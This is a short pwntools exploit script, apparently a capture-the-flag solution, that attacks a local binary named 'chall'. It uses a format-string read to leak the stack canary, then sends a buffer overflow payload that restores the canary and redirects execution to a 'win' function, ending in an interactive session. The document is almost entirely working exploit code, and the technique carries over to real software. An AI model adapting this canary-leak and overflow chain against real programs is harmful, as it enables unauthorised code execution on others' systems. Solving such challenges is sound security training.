
from pwn import *

context.arch = 'amd64'
context.log_level = 'debug'

BINARY = './chall'
elf = ELF(BINARY, checksec=False)

p = process(BINARY)

# Addresses / offsets
RET = 0x40101a
WIN = elf.symbols['win']
OFFSET = 72

# Stage 1: Leak the canary using format string
p.sendlineafter(b'> ', b'%15$p')

p.recvuntil(b'Aku tau kamu suka burung kenari, ')
leak = p.recvline().strip()

canary = int(leak, 16)

log.success(f'Canary: {hex(canary)}')
log.success(f'Win address: {hex(WIN)}')

# Stage 2: Buffer overflow
payload = flat(
    b'A' * OFFSET,
    canary,
    b'B' * 8,       # Saved RBP
    RET,
    WIN             # Saved RIP
)

p.sendlineafter(b'> ', payload)

p.interactive()
